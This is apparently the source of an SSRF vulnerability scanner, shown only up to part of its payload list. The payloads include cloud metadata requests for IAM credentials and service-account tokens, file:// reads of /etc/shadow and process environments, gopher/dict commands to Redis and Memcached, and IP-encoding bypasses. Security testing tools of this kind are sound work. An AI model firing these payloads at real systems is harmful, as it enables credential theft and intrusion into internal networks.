/**
 * Server-Side Request Forgery (SSRF) Vulnerability Scanner
 * Professional-grade SSRF detection engine
 * 
 * Features:
 * - URL parameter SSRF testing
 * - Header-based SSRF (Link, Host, X-Forwarded-*, etc.)
 * - Internal port scanning via SSRF (localhost, 127.0.0.1, 10.x, 172.16.x, 192.168.x)
 * - Cloud metadata endpoint testing (169.254.169.254, metadata.google.internal)
 * - Protocol smuggling attempts (file://, gopher://, dict://, http://)
 * - Redirect-based SSRF
 * - DNS rebinding simulation
 * - Bypass techniques (@ symbol, IPv6, URL encoding, etc.)
 */

import { serve } from 'bun';

// ============================================================================
// Types and Interfaces
// ============================================================================

interface ScanRequest {
  target: string;
  method?: 'GET' | 'POST';
  headers?: Record<string, string>;
  body?: string | Record<string, unknown>;
  params?: Record<string, string>;
  scanTypes?: string[];
  timeout?: number;
  callbackUrl?: string;
  oobCallbackUrl?: string;
}

interface SsrfPayload {
  id: string;
  payload: string;
  category: string;
  subcategory: string;
  targetHost: string;
  targetPort?: number;
  description: string;
  severity: 'critical' | 'high' | 'medium' | 'low' | 'info';
  bypassTechnique: string;
  expectedBehavior: string;
}

interface Vulnerability {
  id: string;
  type: string;
  subtype: string;
  parameter: string;
  payload: string;
  evidence: string;
  confidence: number;
  severity: 'critical' | 'high' | 'medium' | 'low' | 'info';
  targetAccessed?: string;
  remediation: string;
  requestUrl: string;
  responseSnippet: string;
}

interface ScanResult {
  success: boolean;
  target: string;
  timestamp: string;
  duration: number;
  vulnerabilities: Vulnerability[];
  summary: {
    totalVulns: number;
    critical: number;
    high: number;
    medium: number;
    low: number;
    info: number;
  };
  scannedParameters: number;
  testedPayloads: number;
  internalServicesFound: string[];
  error?: string;
}

// ============================================================================
// Comprehensive SSRF Payload Database
// ============================================================================

const SSRF_PAYLOADS: SsrfPayload[] = [
  // ==========================================================================
  // LOCALHOST / LOOPBACK ACCESS ATTEMPTS
  // ==========================================================================
  
  // Basic localhost variations
  { id: 'LOCAL-001', payload: 'http://localhost', category: 'localhost', subcategory: 'basic', targetHost: 'localhost', description: 'Basic localhost access', severity: 'critical', bypassTechnique: 'none', expectedBehavior: 'Connect to local service' },
  { id: 'LOCAL-002', payload: 'http://localhost:80', category: 'localhost', subcategory: 'port-80', targetHost: 'localhost', targetPort: 80, description: 'Localhost port 80', severity: 'critical', bypassTechnique: 'none', expectedBehavior: 'Connect to local web server' },
  { id: 'LOCAL-003', payload: 'http://localhost:8080', category: 'localhost', subcategory: 'port-8080', targetHost: 'localhost', targetPort: 8080, description: 'Localhost port 8080', severity: 'high', bypassTechnique: 'none', expectedBehavior: 'Connect to dev server' },
  { id: 'LOCAL-004', payload: 'http://localhost:443', category: 'localhost', subcategory: 'port-443', targetHost: 'localhost', targetPort: 443, description: 'Localhost HTTPS', severity: 'high', bypassTechnique: 'none', expectedBehavior: 'Connect to local SSL' },
  { id: 'LOCAL-005', payload: 'http://localhost:22', category: 'localhost', subcategory: 'ssh-port', targetHost: 'localhost', targetPort: 22, description: 'SSH port probe', severity: 'medium', bypassTechnique: 'none', expectedBehavior: 'SSH banner or timeout' },
  { id: 'LOCAL-006', payload: 'http://localhost:3306', category: 'localhost', subcategory: 'mysql-port', targetHost: 'localhost', targetPort: 3306, description: 'MySQL port probe', severity: 'medium', bypassTechnique: 'none', expectedBehavior: 'MySQL handshake' },
  { id: 'LOCAL-007', payload: 'http://localhost:5432', category: 'localhost', subcategory: 'postgres-port', targetHost: 'localhost', targetPort: 5432, description: 'PostgreSQL port probe', severity: 'medium', bypassTechnique: 'none', expectedBehavior: 'PostgreSQL handshake' },
  { id: 'LOCAL-008', payload: 'http://localhost:6379', category: 'localhost', subcategory: 'redis-port', targetHost: 'localhost', targetPort: 6379, description: 'Redis port probe', severity: 'medium', bypassTechnique: 'none', expectedBehavior: 'Redis response' },
  { id: 'LOCAL-009', payload: 'http://localhost:27017', category: 'localhost', subcategory: 'mongodb-port', targetHost: 'localhost', targetPort: 27017, description: 'MongoDB port probe', severity: 'medium', bypassTechnique: 'none', expectedBehavior: 'MongoDB response' },
  { id: 'LOCAL-010', payload: 'http://localhost:9200', category: 'localhost', subcategory: 'elasticsearch-port', targetHost: 'localhost', targetPort: 9200, description: 'Elasticsearch port', severity: 'medium', bypassTechnique: 'none', expectedBehavior: 'ES cluster info' },

  // 127.0.0.1 variations
  { id: 'LOOPBACK-001', payload: 'http://127.0.0.1', category: 'loopback', subcategory: 'basic', targetHost: '127.0.0.1', description: 'Basic loopback IP', severity: 'critical', bypassTechnique: 'none', expectedBehavior: 'Connect to loopback' },
  { id: 'LOOPBACK-002', payload: 'http://127.0.0.1:80', category: 'loopback', subcategory: 'port-80', targetHost: '127.0.0.1', targetPort: 80, description: 'Loopback port 80', severity: 'critical', bypassTechnique: 'none', expectedBehavior: 'Web server response' },
  { id: 'LOOPBACK-003', payload: 'http://127.0.0.1:8080', category: 'loopback', subcategory: 'port-8080', targetHost: '127.0.0.1', targetPort: 8080, description: 'Loopback port 8080', severity: 'high', bypassTechnique: 'none', expectedBehavior: 'Dev server response' },
  { id: 'LOOPBACK-004', payload: 'http://127.0.0.0', category: 'loopback', subcategory: 'variant-0', targetHost: '127.0.0.0', description: 'Loopback variant .0.0', severity: 'high', bypassTechnique: 'ip-variation', expectedBehavior: 'Loopback access' },
  { id: 'LOOPBACK-005', payload: 'http://127.0.0.2', category: 'loopback', subcategory: 'variant-2', targetHost: '127.0.0.2', description: 'Loopback variant .0.2', severity: 'high', bypassTechnique: 'ip-variation', expectedBehavior: 'Loopback access' },
  { id: 'LOOPBACK-006', payload: 'http://127.1', category: 'loopback', subcategory: 'shortened', targetHost: '127.1', description: 'Shortened loopback', severity: 'high', bypassTechnique: 'ip-shortening', expectedBehavior: 'Loopback access' },
  { id: 'LOOPBACK-007', payload: 'http://127.0.1', category: 'loopback', subcategory: 'shortened-v2', targetHost: '127.0.1', description: 'Shortened loopback v2', severity: 'high', bypassTechnique: 'ip-shortening', expectedBehavior: 'Loopback access' },
  { id: 'LOOPBACK-008', payload: 'http://0', category: 'loopback', subcategory: 'zero-ip', targetHost: '0', description: 'Zero IP address', severity: 'high', bypassTechnique: 'special-ip', expectedBehavior: 'Loopback access' },
  { id: 'LOOPBACK-009', payload: 'http://0.0.0.0', category: 'loopback', subcategory: 'all-zeros', targetHost: '0.0.0.0', description: 'All zeros IP', severity: 'high', bypassTechnique: 'special-ip', expectedBehavior: 'Local binding' },
  { id: 'LOOPBACK-010', payload: 'http://0177.0.0.1', category: 'loopback', subcategory: 'octal', targetHost: '0177.0.0.1', description: 'Octal notation', severity: 'high', bypassTechnique: 'octal-notation', expectedBehavior: 'Loopback access' },
  { id: 'LOOPBACK-011', payload: 'http://0x7f000001', category: 'loopback', subcategory: 'hex', targetHost: '0x7f000001', description: 'Hexadecimal notation', severity: 'high', bypassTechnique: 'hex-notation', expectedBehavior: 'Loopback access' },
  { id: 'LOOPBACK-012', payload: 'http://2130706433', category: 'loopback', subcategory: 'decimal', targetHost: '2130706433', description: 'Decimal notation', severity: 'high', bypassTechnique: 'decimal-notation', expectedBehavior: 'Loopback access' },
  { id: 'LOOPBACK-013', payload: 'http://0x7f.0.0.1', category: 'loopback', subcategory: 'mixed-hex', targetHost: '0x7f.0.0.1', description: 'Mixed hex notation', severity: 'high', bypassTechnique: 'mixed-notation', expectedBehavior: 'Loopback access' },
  { id: 'LOOPBACK-014', payload: 'http://017700000001', category: 'loopback', subcategory: 'full-octal', targetHost: '017700000001', description: 'Full octal notation', severity: 'high', bypassTechnique: 'octal-full', expectedBehavior: 'Loopback access' },
  { id: 'LOOPBACK-015', payload: 'http://127.0.0.1.', category: 'loopback', subcategory: 'trailing-dot', targetHost: '127.0.0.1.', description: 'Trailing dot', severity: 'high', bypassTechnique: 'trailing-dot', expectedBehavior: 'Loopback access' },

  // IPv6 localhost
  { id: 'IPV6-001', payload: 'http://[::1]', category: 'ipv6-loopback', subcategory: 'basic', targetHost: '::1', description: 'IPv6 loopback', severity: 'critical', bypassTechnique: 'ipv6', expectedBehavior: 'IPv6 loopback access' },
  { id: 'IPV6-002', payload: 'http://[::1]:80', category: 'ipv6-loopback', subcategory: 'port-80', targetHost: '::1', targetPort: 80, description: 'IPv6 loopback port 80', severity: 'critical', bypassTechnique: 'ipv6', expectedBehavior: 'Web server on IPv6' },
  { id: 'IPV6-003', payload: 'http://[::]:80', category: 'ipv6-loopback', subcategory: 'unspecified', targetHost: '::', targetPort: 80, description: 'IPv6 unspecified addr', severity: 'high', bypassTechnique: 'ipv6', expectedBehavior: 'All interfaces' },
  { id: 'IPV6-004', payload: 'http://[0:0:0:0:0:0:0:1]', category: 'ipv6-loopback', subcategory: 'expanded', targetHost: '0:0:0:0:0:0:0:1', description: 'Expanded IPv6 loopback', severity: 'high', bypassTechnique: 'ipv6-expanded', expectedBehavior: 'Loopback access' },
  { id: 'IPV6-005', payload: 'http://[0000:0000:0000:0000:0000:0000:0000:0001]', category: 'ipv6-loopback', subcategory: 'zero-padded', targetHost: '0000:0000:0000:0000:0000:0000:0000:0001', description: 'Zero-padded IPv6', severity: 'high', bypassTechnique: 'ipv6-padding', expectedBehavior: 'Loopback access' },

  // ==========================================================================
  // PRIVATE NETWORK RANGE SCANNING
  // ==========================================================================
  
  // 10.0.0.0/8 range (RFC 1918)
  { id: 'RFC1918-A-001', payload: 'http://10.0.0.1', category: 'private-network', subcategory: '10-range', targetHost: '10.0.0.1', description: 'Private network 10.0.0.1', severity: 'critical', bypassTechnique: 'none', expectedBehavior: 'Internal host access' },
  { id: 'RFC1918-A-002', payload: 'http://10.0.0.1:80', category: 'private-network', subcategory: '10-web', targetHost: '10.0.0.1', targetPort: 80, description: 'Internal web server', severity: 'critical', bypassTechnique: 'none', expectedBehavior: 'Web server response' },
  { id: 'RFC1918-A-003', payload: 'http://10.255.255.254', category: 'private-network', subcategory: '10-edge', targetHost: '10.255.255.254', description: '10.x edge address', severity: 'high', bypassTechnique: 'none', expectedBehavior: 'Network scan' },
  { id: 'RFC1918-A-004', payload: 'http://10.0.0.0', category: 'private-network', subcategory: '10-network', targetHost: '10.0.0.0', description: '10.x network addr', severity: 'medium', bypassTechnique: 'none', expectedBehavior: 'Network response' },
  { id: 'RFC1918-A-005', payload: 'http://10.10.10.10', category: 'private-network', subcategory: '10-common', targetHost: '10.10.10.10', description: 'Common private IP', severity: 'high', bypassTechnique: 'none', expectedBehavior: 'Internal host' },

  // 172.16.0.0/12 range (RFC 1918)
  { id: 'RFC1918-B-001', payload: 'http://172.16.0.1', category: 'private-network', subcategory: '172-start', targetHost: '172.16.0.1', description: '172.16 start of range', severity: 'critical', bypassTechnique: 'none', expectedBehavior: 'Internal host access' },
  { id: 'RFC1918-B-002', payload: 'http://172.16.0.1:80', category: 'private-network', subcategory: '172-web', targetHost: '172.16.0.1', targetPort: 80, description: '172.16 web server', severity: 'critical', bypassTechnique: 'none', expectedBehavior: 'Web server response' },
  { id: 'RFC1918-B-003', payload: 'http://172.31.255.254', category: 'private-network', subcategory: '172-end', targetHost: '172.31.255.254', description: '172.x end of range', severity: 'high', bypassTechnique: 'none', expectedBehavior: 'Network scan' },
  { id: 'RFC1918-B-004', payload: 'http://172.20.0.1', category: 'private-network', subcategory: '172-mid', targetHost: '172.20.0.1', description: '172.x mid range', severity: 'high', bypassTechnique: 'none', expectedBehavior: 'Internal host' },
  { id: 'RFC1918-B-005', payload: 'http://172.16.1.1', category: 'private-network', subcategory: '172-gateway', targetHost: '172.16.1.1', description: 'Common gateway IP', severity: 'high', bypassTechnique: 'none', expectedBehavior: 'Gateway device' },

  // 192.168.0.0/16 range (RFC 1918)
  { id: 'RFC1918-C-001', payload: 'http://192.168.0.1', category: 'private-network', subcategory: '192-gateway', targetHost: '192.168.0.1', description: 'Common gateway/router', severity: 'critical', bypassTechnique: 'none', expectedBehavior: 'Router admin panel' },
  { id: 'RFC1918-C-002', payload: 'http://192.168.0.1:80', category: 'private-network', subcategory: '192-router', targetHost: '192.168.0.1', targetPort: 80, description: 'Router HTTP interface', severity: 'critical', bypassTechnique: 'none', expectedBehavior: 'Router response' },
  { id: 'RFC1918-C-003', payload: 'http://192.168.1.1', category: 'private-network', subcategory: '192-alt-gateway', targetHost: '192.168.1.1', description: 'Alt gateway IP', severity: 'critical', bypassTechnique: 'none', expectedBehavior: 'Router admin panel' },
  { id: 'RFC1918-C-004', payload: 'http://192.168.100.1', category: 'private-network', subcategory: '192-enterprise', targetHost: '192.168.100.1', description: 'Enterprise subnet', severity: 'high', bypassTechnique: 'none', expectedBehavior: 'Enterprise host' },
  { id: 'RFC1918-C-005', payload: 'http://192.168.255.254', category: 'private-network', subcategory: '192-edge', targetHost: '192.168.255.254', description: '192.x edge address', severity: 'high', bypassTechnique: 'none', expectedBehavior: 'Network scan' },

  // ==========================================================================
  // CLOUD METADATA ENDPOINTS
  // ==========================================================================
  
  // AWS EC2 Metadata
  { id: 'AWS-META-001', payload: 'http://169.254.169.254/latest/meta-data/', category: 'cloud-metadata', subcategory: 'aws-base', targetHost: '169.254.169.254', description: 'AWS metadata base', severity: 'critical', bypassTechnique: 'none', expectedBehavior: 'Metadata listing' },
  { id: 'AWS-META-002', payload: 'http://169.254.169.254/latest/meta-data/ami-id', category: 'cloud-metadata', subcategory: 'aws-ami', targetHost: '169.254.169.254', description: 'AMI ID', severity: 'critical', bypassTechnique: 'none', expectedBehavior: 'AMI identifier' },
  { id: 'AWS-META-003', payload: 'http://169.254.169.254/latest/meta-data/local-ipv4', category: 'cloud-metadata', subcategory: 'aws-local-ip', targetHost: '169.254.169.254', description: 'Local IPv4', severity: 'critical', bypassTechnique: 'none', expectedBehavior: 'Instance IP' },
  { id: 'AWS-META-004', payload: 'http://169.254.169.254/latest/meta-data/public-ipv4', category: 'cloud-metadata', subcategory: 'aws-public-ip', targetHost: '169.254.169.254', description: 'Public IPv4', severity: 'critical', bypassTechnique: 'none', expectedBehavior: 'Public IP' },
  { id: 'AWS-META-005', payload: 'http://169.254.169.254/latest/meta-data/hostname', category: 'cloud-metadata', subcategory: 'aws-hostname', targetHost: '169.254.169.254', description: 'Hostname', severity: 'high', bypassTechnique: 'none', expectedBehavior: 'Instance hostname' },
  { id: 'AWS-META-006', payload: 'http://169.254.169.254/latest/meta-data/mac', category: 'cloud-metadata', subcategory: 'aws-mac', targetHost: '169.254.169.254', description: 'MAC address', severity: 'high', bypassTechnique: 'none', expectedBehavior: 'MAC address' },
  { id: 'AWS-META-007', payload: 'http://169.254.169.254/latest/meta-data/security-groups', category: 'cloud-metadata', subcategory: 'aws-sg', targetHost: '169.254.169.254', description: 'Security groups', severity: 'high', bypassTechnique: 'none', expectedBehavior: 'SG names' },
  { id: 'AWS-META-008', payload: 'http://169.254.169.254/latest/meta-data/instance-id', category: 'cloud-metadata', subcategory: 'aws-instance-id', targetHost: '169.254.169.254', description: 'Instance ID', severity: 'high', bypassTechnique: 'none', expectedBehavior: 'Instance ID' },
  { id: 'AWS-META-009', payload: 'http://169.254.169.254/latest/meta-data/instance-type', category: 'cloud-metadata', subcategory: 'aws-instance-type', targetHost: '169.254.169.254', description: 'Instance type', severity: 'medium', bypassTechnique: 'none', expectedBehavior: 'Instance type' },
  { id: 'AWS-META-010', payload: 'http://169.254.169.254/latest/meta-data/profile', category: 'cloud-metadata', subcategory: 'aws-profile', targetHost: '169.254.169.254', description: 'IAM profile', severity: 'critical', bypassTechnique: 'none', expectedBehavior: 'IAM role name' },
  { id: 'AWS-META-011', payload: 'http://169.254.169.254/latest/meta-data/iam/security-credentials/', category: 'cloud-metadata', subcategory: 'aws-iam-base', targetHost: '169.254.169.254', description: 'IAM credentials base', severity: 'critical', bypassTechnique: 'none', expectedBehavior: 'Role listing' },
  { id: 'AWS-META-012', payload: 'http://169.254.169.254/latest/user-data/', category: 'cloud-metadata', subcategory: 'aws-userdata', targetHost: '169.254.169.254', description: 'User data', severity: 'high', bypassTechnique: 'none', expectedBehavior: 'User script/data' },
  { id: 'AWS-META-013', payload: 'http://169.254.169.254/latest/dynamic/instance-identity/document', category: 'cloud-metadata', subcategory: 'aws-identity-doc', targetHost: '169.254.169.254', description: 'Identity document', severity: 'critical', bypassTechnique: 'none', expectedBehavior: 'JSON identity doc' },
  { id: 'AWS-META-014', payload: 'http://169.254.169.254/latest/meta-data/network/interfaces/macs/', category: 'cloud-metadata', subcategory: 'aws-nics', targetHost: '169.254.169.254', description: 'Network interfaces', severity: 'medium', bypassTechnique: 'none', expectedBehavior: 'NIC MAC list' },
  { id: 'AWS-META-015', payload: 'http://169.254.169.254/latest/meta-data/public-keys/0/openssh-key', category: 'cloud-metadata', subcategory: 'aws-ssh-key', targetHost: '169.254.169.254', description: 'SSH public key', severity: 'critical', bypassTechnique: 'none', expectedBehavior: 'SSH key content' },

  // GCP Metadata
  { id: 'GCP-META-001', payload: 'http://metadata.google.internal/computeMetadata/v1/', category: 'cloud-metadata', subcategory: 'gcp-base', targetHost: 'metadata.google.internal', description: 'GCP metadata base', severity: 'critical', bypassTechnique: 'dns-rebinding', expectedBehavior: 'GCP metadata' },
  { id: 'GCP-META-002', payload: 'http://metadata.google.internal/computeMetadata/v1/project/id', category: 'cloud-metadata', subcategory: 'gcp-project-id', targetHost: 'metadata.google.internal', description: 'Project ID', severity: 'high', bypassTechnique: 'dns-rebinding', expectedBehavior: 'Project ID' },
  { id: 'GCP-META-003', payload: 'http://metadata.google.internal/computeMetadata/v1/project/name', category: 'cloud-metadata', subcategory: 'gcp-project-name', targetHost: 'metadata.google.internal', description: 'Project name', severity: 'medium', bypassTechnique: 'dns-rebinding', expectedBehavior: 'Project name' },
  { id: 'GCP-META-004', payload: 'http://metadata.google.internal/computeMetadata/v1/instance/id', category: 'cloud-metadata', subcategory: 'gcp-instance-id', targetHost: 'metadata.google.internal', description: 'Instance ID', severity: 'high', bypassTechnique: 'dns-rebinding', expectedBehavior: 'Instance ID' },
  { id: 'GCP-META-005', payload: 'http://metadata.google.internal/computeMetadata/v1/instance/hostname', category: 'cloud-metadata', subcategory: 'gcp-hostname', targetHost: 'metadata.google.internal', description: 'Hostname', severity: 'medium', bypassTechnique: 'dns-rebinding', expectedBehavior: 'Hostname' },
  { id: 'GCP-META-006', payload: 'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token', category: 'cloud-metadata', subcategory: 'gcp-token', targetHost: 'metadata.google.internal', description: 'Service account token', severity: 'critical', bypassTechnique: 'dns-rebinding', expectedBehavior: 'OAuth token' },
  { id: 'GCP-META-007', payload: 'http://169.254.169.254/computeMetadata/v1/', category: 'cloud-metadata', subcategory: 'gcp-link-local', targetHost: '169.254.169.254', description: 'GCP link-local fallback', severity: 'critical', bypassTechnique: 'link-local', expectedBehavior: 'GCP metadata' },

  // Azure Instance Metadata
  { id: 'AZURE-META-001', payload: 'http://169.254.169.254/metadata/instance?api-version=2021-02-01', category: 'cloud-metadata', subcategory: 'azure-instance', targetHost: '169.254.169.254', description: 'Azure instance metadata', severity: 'critical', bypassTechnique: 'none', expectedBehavior: 'Azure VM info' },
  { id: 'AZURE-META-002', payload: 'http://169.254.169.254/metadata/instance/compute?api-version=2021-02-01', category: 'cloud-metadata', subcategory: 'azure-compute', targetHost: '169.254.169.254', description: 'Azure compute info', severity: 'high', bypassTechnique: 'none', expectedBehavior: 'Compute details' },
  { id: 'AZURE-META-003', payload: 'http://169.254.169.254/metadata/instance/network?api-version=2021-02-01', category: 'cloud-metadata', subcategory: 'azure-network', targetHost: '169.254.169.254', description: 'Azure network info', severity: 'high', bypassTechnique: 'none', expectedBehavior: 'Network config' },
  { id: 'AZURE-META-004', payload: 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/', category: 'cloud-metadata', subcategory: 'azure-token', targetHost: '169.254.169.254', description: 'Azure managed identity token', severity: 'critical', bypassTechnique: 'none', expectedBehavior: 'OAuth token' },

  // Alibaba Cloud Metadata
  { id: 'ALIBABA-META-001', payload: 'http://100.100.100.200/latest/meta-data/', category: 'cloud-metadata', subcategory: 'alibaba-base', targetHost: '100.100.100.200', description: 'Alibaba metadata base', severity: 'critical', bypassTechnique: 'none', expectedBehavior: 'Alibaba metadata' },
  { id: 'ALIBABA-META-002', payload: 'http://100.100.100.200/latest/meta-data/eipv4', category: 'cloud-metadata', subcategory: 'alibaba-eip', targetHost: '100.100.100.200', description: 'Elastic IP', severity: 'high', bypassTechnique: 'none', expectedBehavior: 'Public IP' },
  { id: 'ALIBABA-META-003', payload: 'http://100.100.100.200/latest/meta-data/instance-id', category: 'cloud-metadata', subcategory: 'alibaba-instance-id', targetHost: '100.100.100.200', description: 'Instance ID', severity: 'high', bypassTechnique: 'none', expectedBehavior: 'Instance ID' },

  // DigitalOcean / Vultr / Others
  { id: 'DO-META-001', payload: 'http://169.254.169.254/metadata/v1.json', category: 'cloud-metadata', subcategory: 'digitalocean', targetHost: '169.254.169.254', description: 'DigitalOcean metadata', severity: 'high', bypassTechnique: 'none', expectedBehavior: 'Droplet metadata' },
  { id: 'VULTR-META-001', payload: 'https://api.vultr.com/internal/metadata', category: 'cloud-metadata', subcategory: 'vultr', targetHost: 'api.vultr.com', description: 'Vultr metadata', severity: 'medium', bypassTechnique: 'none', expectedBehavior: 'Instance metadata' },

  // ==========================================================================
  // PROTOCOL SMUGGLING
  // ==========================================================================
  
  { id: 'PROTO-FILE-001', payload: 'file:///etc/passwd', category: 'protocol-smuggling', subcategory: 'file-passwd', targetHost: '', description: 'Read /etc/passwd', severity: 'critical', bypassTechnique: 'file-protocol', expectedBehavior: 'File contents' },
  { id: 'PROTO-FILE-002', payload: 'file:///etc/shadow', category: 'protocol-smuggling', subcategory: 'file-shadow', targetHost: '', description: 'Read /etc/shadow', severity: 'critical', bypassTechnique: 'file-protocol', expectedBehavior: 'Shadow file' },
  { id: 'PROTO-FILE-003', payload: 'file:///etc/hosts', category: 'protocol-smuggling', subcategory: 'file-hosts', targetHost: '', description: 'Read /etc/hosts', severity: 'high', bypassTechnique: 'file-protocol', expectedBehavior: 'Hosts file' },
  { id: 'PROTO-FILE-004', payload: 'file:///etc/resolv.conf', category: 'protocol-smuggling', subcategory: 'file-resolv', targetHost: '', description: 'DNS config', severity: 'medium', bypassTechnique: 'file-protocol', expectedBehavior: 'DNS servers' },
  { id: 'PROTO-FILE-005', payload: 'file:///proc/self/environ', category: 'protocol-smuggling', subcategory: 'file-proc-env', targetHost: '', description: 'Process environment', severity: 'critical', bypassTechnique: 'file-protocol', expectedBehavior: 'Env variables' },
  { id: 'PROTO-FILE-006', payload: 'file:///proc/self/cmdline', category: 'protocol-smuggling', subcategory: 'file-cmdline', targetHost: '', description: 'Process command line', severity: 'high', bypassTechnique: 'file-protocol', expectedBehavior: 'Command args' },
  { id: 'PROTO-FILE-007', payload: 'file:///var/www/html/config.php', category: 'protocol-smuggling', subcategory: 'file-config', targetHost: '', description: 'Config file read', severity: 'critical', bypassTechnique: 'file-protocol', expectedBehavior: 'PHP config' },
  { id: 'PROTO-FILE-008', payload: 'file:///C:/Windows/win.ini', category: 'protocol-smuggling', subcategory: 'file-win-ini', targetHost: '', description: 'Windows win.ini', severity: 'high', bypassTechnique: 'file-protocol', expectedBehavior: 'Windows config' },
  { id: 'PROTO-FILE-009', payload: 'file:///C:/Windows/System32/drivers/etc/hosts', category: 'protocol-smuggling', subcategory: 'file-win-hosts', targetHost: '', description: 'Windows hosts', severity: 'medium', bypassTechnique: 'file-protocol', expectedBehavior: 'Windows hosts' },
  { id: 'PROTO-FILE-010', payload: 'file:///C:/boot.ini', category: 'protocol-smuggling', subcategory: 'file-boot-ini', targetHost: '', description: 'Windows boot.ini', severity: 'medium', bypassTechnique: 'file-protocol', expectedBehavior: 'Boot config' },

  // Gopher protocol for arbitrary TCP interaction
  { id: 'PROTO-GOPHER-001', payload: 'gopher://127.0.0.1:6379/_INFO', category: 'protocol-smuggling', subcategory: 'gopher-redis', targetHost: '127.0.0.1', targetPort: 6379, description: 'Redis INFO command', severity: 'critical', bypassTechnique: 'gopher-protocol', expectedBehavior: 'Redis info' },
  { id: 'PROTO-GOPHER-002', payload: 'gopher://127.0.0.1:3306/_', category: 'protocol-smuggling', subcategory: 'gopher-mysql', targetHost: '127.0.0.1', targetPort: 3306, description: 'MySQL probe', severity: 'high', bypassTechnique: 'gopher-protocol', expectedBehavior: 'MySQL handshake' },
  { id: 'PROTO-GOPHER-003', payload: 'gopher://127.0.0.1:11211/_stats', category: 'protocol-smuggling', subcategory: 'gopher-memcached', targetHost: '127.0.0.1', targetPort: 11211, description: 'Memcached stats', severity: 'high', bypassTechnique: 'gopher-protocol', expectedBehavior: 'Memcached stats' },
  { id: 'PROTO-GOPHER-004', payload: 'gopher://127.0.0.1:23/_SSH-2.0-Test', category: 'protocol-smuggling', subcategory: 'gopher-ssh', targetHost: '127.0.0.1', targetPort: 23, description: 'Telnet/SSH probe', severity: 'medium', bypassTechnique: 'gopher-protocol', expectedBehavior: 'Banner grab' },
  { id: 'PROTO-GOPHER-005', payload: 'gopher://127.0.0.1:25/_HELO test\r\nQUIT\r\n', category: 'protocol-smuggling', subcategory: 'gopher-smtp', targetHost: '127.0.0.1', targetPort: 25, description: 'SMTP probe', severity: 'medium', bypassTechnique: 'gopher-protocol', expectedBehavior: 'SMTP banner' },

  // Dict protocol
  { id: 'PROTO-DICT-001', payload: 'dict://127.0.0.1:6379/INFO', category: 'protocol-smuggling', subcategory: 'dict-redis', targetHost: '127.0.0.1', targetPort: 6379, description: 'Dict Redis INFO', severity: 'high', bypassTechnique: 'dict-protocol', expectedBehavior: 'Redis info' },
  { id: 'PROTO-DICT-002', payload: 'dict://127.0.0.1:11211/stats', category: 'protocol-smuggling', subcategory: 'dict-memcached', targetHost: '127.0.0.1', targetPort: 11211, description: 'Dict Memcached stats', severity: 'high', bypassTechnique: 'dict-protocol', expectedBehavior: 'Memcached stats' },

  // HTTP variants
  { id: 'PROTO-HTTP-001', payload: 'http://127.0.0.1:80/admin', category: 'protocol-smuggling', subcategory: 'http-admin-path', targetHost: '127.0.0.1', targetPort: 80, description: 'Admin path access', severity: 'critical', bypassTechnique: 'path-traversal', expectedBehavior: 'Admin page' },
  { id: 'PROTO-HTTP-002', payload: 'http://127.0.0.1:8080/api', category: 'protocol-smuggling', subcategory: 'http-api-path', targetHost: '127.0.0.1', targetPort: 8080, description: 'API path access', severity: 'high', bypassTechnique: 'path-traversal', expectedBehavior: 'API response' },
  { id: 'PROTO-HTTP-003', payload: 'http://127.0.0.1:9090/metrics', category: 'protocol-smuggling', subcategory: 'http-metrics', targetHost: '127.0.0.1', targetPort: 9090, description: 'Prometheus metrics', severity: 'medium', bypassTechnique: 'path-traversal', expectedBehavior: 'Metrics data' },

  // ==========================================================================
  // BYPASS TECHNIQUES
  // ==========================================================================
  
  // URL parsing bypasses
  { id: 'BYPASS-URL-001', payload: 'http://evil.com@127.0.0.1', category: 'bypass', subcategory: 'auth-bypass', targetHost: '127.0.0.1', description: '@ credential bypass', severity: 'critical', bypassTechnique: 'auth-injection', expectedBehavior: 'Connect to 127.0.0.1' },
  { id: 'BYPASS-URL-002', payload: 'http://evil.com@localhost', category: 'bypass', subcategory: 'auth-bypass-local', targetHost: 'localhost', description: '@ with localhost', severity: 'critical', bypassTechnique: 'auth-injection', expectedBehavior: 'Connect to localhost' },
  { id: 'BYPASS-URL-003', payload: 'http://google.com#@127.0.0.1', category: 'bypass', subcategory: 'fragment-bypass', targetHost: '127.0.0.1', description: '# fragment bypass', severity: 'high', bypassTechnique: 'fragment-injection', expectedBehavior: 'Fragment ignored' },
  { id: 'BYPASS-URL-004', payload: 'http://google.com\@127.0.0.1', category: 'bypass', subcategory: 'backslash-auth', targetHost: '127.0.0.1', description: 'Backslash @ bypass', severity: 'high', bypassTechnique: 'backslash-auth', expectedBehavior: 'Parse as auth' },
  { id: 'BYPASS-URL-005', payload: '//127.0.0.1', category: 'bypass', subcategory: 'protocol-relative', targetHost: '127.0.0.1', description: 'Protocol relative', severity: 'high', bypassTechnique: 'protocol-relative', expectedBehavior: 'Use current protocol' },
  { id: 'BYPASS-URL-006', payload: '\\127.0.0.1', category: 'bypass', subcategory: 'backslash-path', targetHost: '127.0.0.1', description: 'Backslash path', severity: 'high', bypassTechnique: 'backslash-path', expectedBehavior: 'UNC path (Win)' },
  { id: 'BYPASS-URL-007', payload: 'http://127.0.0.1%00.evil.com', category: 'bypass', subcategory: 'null-byte-domain', targetHost: '127.0.0.1', description: 'Null byte in domain', severity: 'high', bypassTechnique: 'null-byte', expectedBehavior: 'Truncate at null' },
  { id: 'BYPASS-URL-008', payload: 'http://127.0.0.1%0d%0a.evil.com', category: 'bypass', subcategory: 'crlf-domain', targetHost: '127.0.0.1', description: 'CRLF in domain', severity: 'high', bypassTechnique: 'crlf-injection', expectedBehavior: 'CRLF handling' },
  { id: 'BYPASS-URL-009', payload: 'http://127。0。0。1', category: 'bypass', subcategory: 'unicode-dots', targetHost: '127.0.0.1', description: 'Unicode dots', severity: 'high', bypassTechnique: 'unicode-normalization', expectedBehavior: 'Normalize to ASCII' },
  { id: 'BYPASS-URL-010', payload: 'http://１２７．０．０．１', category: 'bypass', subcategory: 'fullwidth-chars', targetHost: '127.0.0.1', description: 'Fullwidth digits', severity: 'high', bypassTechnique: 'unicode-fullwidth', expectedBehavior: 'Width normalization' },
  { id: 'BYPASS-URL-011', payload: 'http://0x7f.0x0.0x0.0x1', category: 'bypass', subcategory: 'hex-octets', targetHost: '127.0.0.1', description: 'Hex octets', severity: 'high', bypassTechnique: 'hex-octet', expectedBehavior: 'Hex parse' },
